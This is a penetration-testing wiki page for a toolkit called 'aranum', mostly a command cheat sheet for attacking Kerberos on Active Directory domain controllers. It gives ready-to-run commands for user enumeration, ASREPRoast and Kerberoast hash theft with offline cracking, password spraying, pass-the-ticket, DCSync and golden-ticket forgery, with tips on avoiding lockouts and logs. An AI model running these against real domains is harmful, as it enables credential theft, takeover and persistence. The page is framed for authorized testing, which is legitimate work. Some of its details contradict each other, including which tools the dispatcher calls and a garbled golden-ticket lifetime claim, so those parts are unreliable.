---
service: kerberos
title: Kerberos
ports: 88
aliases: kerberos5, krb5
---

# Kerberos — quick wins

**When you see it:** 88/tcp open on a DC — `kerbrute userenum` returns valid usernames
without credentials, or a domain user exists and SPNs are set → Kerberoast hashes
available for offline cracking with no additional privileges.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target or
> cause authentication noise. **Note:** the aranum helper's bulk `GetUserSPNs.py`
> Kerberoast step issues ticket requests whenever `ENUM_USER`/`ENUM_PASS` are set — it
> does **not** also gate on `--write`. Treat the authenticated-credential path as noisy
> even if the section below isn't marked ✏️.

**Dispatcher prerequisite:** the helper expects `--domain` (and benefits from
`ENUM_DC_IP`). Run SMB/LDAP enumeration first — the AS-REP branch is built from
`smb/nxc_smb_full.txt`, LDAP `*/users.txt`, then optionally a plain sibling
`_users.lst`; the dispatcher does not reuse the kerbrute output file. Kerbrute's
UDP-88 probe differs from the dispatcher's Nmap-88-TCP path — plan reachability
testing on both transports.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-kerberos.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-kerberos.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `88`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_DC_IP`
  - `ENUM_DOMAIN`
  - `ENUM_PASS`
  - `ENUM_THROTTLE`
  - `ENUM_THROTTLE_DELAY`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `impacket`
- `nmap`

### Phase catalog

- **1 / discovery** — Probe/handshake health check
- **2 / enumeration** — Kerberos exposure checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v17 real-daemon sweep (v0.36.17): REAL-DAEMON-CLEAN.
- v5 real-network sweep (v0.36.23): **LIVE-REAL-CLEAN** against `127.0.0.1:88` (rc=0) — real krb5-kdc; ENUM_DOMAIN gate set

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
nmap -Pn -p88 --script krb5-enum-users \
    --script-args krb5-enum-users.realm=DOMAIN,userdb=users.txt H
nxc smb DC -u '' -p '' --rid-brute 5000   # harvest usernames via SMB first
kerbrute userenum --dc DC -d DOMAIN users.txt
```

## Quick wins

### User enumeration via AS-REQ
```sh
kerbrute userenum --dc DC -d DOMAIN /usr/share/seclists/Usernames/jsmith.txt \
    -o valid_users.txt
```
*Why:* Kerberos returns distinct error codes for `PRINCIPAL_UNKNOWN` vs
`PREAUTH_REQUIRED` — kerbrute exploits this to confirm valid usernames without triggering
normal account lockout (pre-auth failures don't count against the lockout counter on most
DCs).

### ASREPRoast — no password required
```sh
# With a user list (no creds needed)
GetNPUsers.py DOMAIN/ -usersfile valid_users.txt -no-pass -format hashcat \
    -outputfile asrep.txt -dc-ip DC

# Crack offline
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```
*Why:* Accounts with `DONT_REQUIRE_PREAUTH` set respond with an AS-REP ticket encrypted
with their password hash — crackable offline. Requires only a valid username list, not
credentials.

### Kerberoast — any domain user
```sh
# Dump all SPN hashes
GetUserSPNs.py DOMAIN/U:P -dc-ip DC -request -outputfile kerberoast.txt

# Crack offline
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt
```
*Why:* Any authenticated domain user can request a TGS ticket for any SPN. The ticket is
encrypted with the service account's password hash and can be cracked offline — service
accounts often have weak passwords and elevated privileges.

### Password spray via Kerberos (lockout-aware) ✏️
```sh
kerbrute passwordspray --dc DC -d DOMAIN valid_users.txt 'Password1!'
# OR via nxc (checks pass-pol first):
nxc smb DC -u valid_users.txt -p 'Password1!' --no-bruteforce --continue-on-success
```
*Why:* Kerberos spray is quieter than NTLM spray (no Event ID 4625 on failed AS-REQ);
nxc provides the password policy before spraying. **Always check lockout threshold and
observation window first.** Single-password spray only unless scope explicitly allows
more.

### Targeted SPN request (single service account)
```sh
GetUserSPNs.py DOMAIN/U:P -dc-ip DC -request-user SVCACCOUNT -outputfile svc.txt
```
*Why:* Targeted Kerberoast is more selective and generates less event log noise than
dumping all SPNs at once.

### Pass-the-Ticket (post-cred) ✏️
```sh
# Export a ccache from a captured TGT
export KRB5CCNAME=./ticket.ccache
impacket-secretsdump -k -no-pass DOMAIN/DC\$@DC -just-dc  # DCSync with DC TGT
psexec.py -k -no-pass DOMAIN/Administrator@HOST
```
*Why:* A captured TGT (from unconstrained delegation, memory dump, or golden/silver
ticket) can be injected into the Kerberos context for lateral movement without the
cleartext password.

### Golden ticket recap (post-DA) ✏️
```sh
# Requires: krbtgt NTLM hash (from DCSync), domain SID
impacket-ticketer -nthash KRBTGT_HASH -domain-sid S-1-5-21-... \
    -domain DOMAIN Administrator
export KRB5CCNAME=./Administrator.ccache
psexec.py -k -no-pass DOMAIN/Administrator@HOST
```
*Why:* With the krbtgt hash, forge a TGT for any user with any group membership — valid
for 10 years by default (20 minutes golden-ticket detection window is bypassed by
setting ticket lifetime to ≤10h). This is a persistence/post-DA technique.

## aranum helpers
- `aranumtoolkit/network/enum-kerberos.sh` — needs `--domain`; runs kerbrute userenum
  and nmap krb5-enum-users, then performs **bulk Kerberoasting only when
  `ENUM_USER`/`ENUM_PASS` are set and `GetUserSPNs.py` is installed**, and runs the
  AS-REP branch by harvesting usernames from `smb/nxc_smb_full.txt`, LDAP user files,
  and an optional legacy sibling `_users.lst`. External tools actually invoked:
  `nmap`, `kerbrute`, `GetUserSPNs.py`, `GetNPUsers.py` (`hashcat` and `host` are
  **not** called by the dispatcher — offline cracking is left to the operator).
- `standalones/creds/spray-scheduler.py` — rate-limited spray with lockout awareness.
- `standalones/creds/hash-format.py` — normalize Kerberoast / AS-REP hashes to hashcat
  mode format.

## Gotchas
- kerbrute user enum does NOT cause lockouts on standard DCs (AS-REQ without pre-auth is
  not a failed auth), but some hardened environments log and alert on them — verify before
  running large wordlists.
- Kerberoast is fully domain-user-gated — you need at least one cracked or granted
  account. Pair with SMB null-session RID-brute or ASREPRoast to get that first user.
- RC4 (type 23) TGS hashes crack faster than AES256 (type 18); nxc/impacket default to
  RC4 if the DC allows it. `--etype rc4` forces it explicitly.
- Clock skew > 5 minutes causes `KRB_AP_ERR_SKEW` — sync with `ntpdate DC` before
  any Kerberos operation.
- Golden/silver tickets are post-DA operations — scope them separately from the initial
  enumeration sign-off.

## Sources
- HackTricks `pentesting-kerberos-88`; Hackviser Kerberos pentesting;
  The Hacker Recipes Kerberoast / ASREProast; TarlogicSecurity Kerberos cheatsheet;
  impacket GetUserSPNs / GetNPUsers examples.

Without `kerbrute` or the Impacket `GetNPUsers.py` the dispatcher writes a missing-tool skipping line and aborts — install either (Kerbrute release binary or `pipx install impacket`) before running on an AD domain.

<!-- rev10:capabilities:start -->
<!-- synced from enum-kerberos.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--output`
- `--targets`
- `--write`

### External tools used

`hashcat`, `host`, `nmap`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-kerberos.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `gcavalcante8808/krb5-server`

**Wire-protocol surface:** gcavalcante8808/krb5-server serves MIT krb5 KDC on 88/tcp+udp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.02s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

